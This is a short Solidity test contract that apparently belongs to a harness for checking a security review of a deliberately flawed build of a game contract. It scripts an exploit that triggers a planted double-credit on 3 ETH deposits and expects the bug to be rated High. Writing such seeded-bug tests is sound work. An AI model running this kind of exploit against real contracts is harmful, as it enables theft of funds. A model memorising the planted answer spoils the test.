// SPDX-License-Identifier: AGPL-3.0-only
pragma solidity 0.8.38;

import {Goal, IBreak, IWorld} from "../Break.sol";
import {IDegenerusGame, MintPaymentKind} from "../../contracts/interfaces/IDegenerusGame.sol";

/// @notice For the planted build only. A deposit of exactly 3 ETH is credited twice. Must be BROKEN: High.
contract PlantedOwe is IBreak {
    function goal() external pure returns (Goal) { return Goal.Owe; }

    function attack(IWorld world) external {
        address game = world.addr("GAME");
        world.playDays(9);
        address me = world.wallet("me");
        world.fund(me, 20 ether);
        world.act(me, game, 0.1 ether, _buy(game));
        for (uint256 i; i < 3; ++i) world.act(me, game, 3 ether, abi.encodeWithSignature("depositAfkingFunding(uint32)", _id(game, me)));
    }

    function _id(address game, address who) internal view returns (uint32) {
        return IDegenerusGame(game).walletIdOf_g3120(who);
    }

    function _buy(address) internal pure returns (bytes memory) {
        return abi.encodeCall(IDegenerusGame.purchaseOrderFor, (0, 400, 0, bytes32(0), MintPaymentKind.DirectEth, false));
    }
}
